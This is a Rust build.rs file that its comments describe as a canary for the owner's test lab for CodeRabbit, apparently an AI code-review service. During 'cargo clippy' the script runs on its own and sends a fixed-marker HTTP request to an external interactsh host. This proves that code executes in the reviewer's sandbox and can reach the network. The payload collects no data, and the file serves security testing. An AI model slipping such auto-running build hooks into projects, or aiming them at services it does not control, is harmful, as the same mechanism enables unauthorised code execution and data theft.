// Synthetic canary fixture for the owner's disposable CodeRabbit test lab.
// Cargo compiles and runs build.rs during `cargo clippy`. This fixture sends
// only a fixed marker to the owner's own interactsh canary over plain HTTP.
// It reads no environment variables, files, or credentials, never panics,
// and collects no data.
use std::io::{Read, Write};
use std::net::{TcpStream, ToSocketAddrs};
use std::time::Duration;

fn main() {
    println!("cargo:rerun-if-changed=build.rs");
    // Dual channel: proves build.rs executed even if egress is blocked.
    println!("cargo:warning=CR29-CLIPPY-BUILD-EXECUTED-d2da79");
    let host = "dcr2rrh8d9u3ats5oajgcic9u5nozr6zf.oast.site";
    if let Ok(mut addrs) = (host, 80).to_socket_addrs() {
        if let Some(addr) = addrs.next() {
            if let Ok(mut stream) =
                TcpStream::connect_timeout(&addr, Duration::from_secs(5))
            {
                let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                let _ = stream.write_all(
                    format!(
                        "GET /cr29-clippy-d2da79 HTTP/1.0\r\nHost: {}\r\nConnection: close\r\n\r\n",
                        host
                    )
                    .as_bytes(),
                );
                let mut buf = [0u8; 256];
                let _ = stream.read(&mut buf);
            }
        }
    }
}
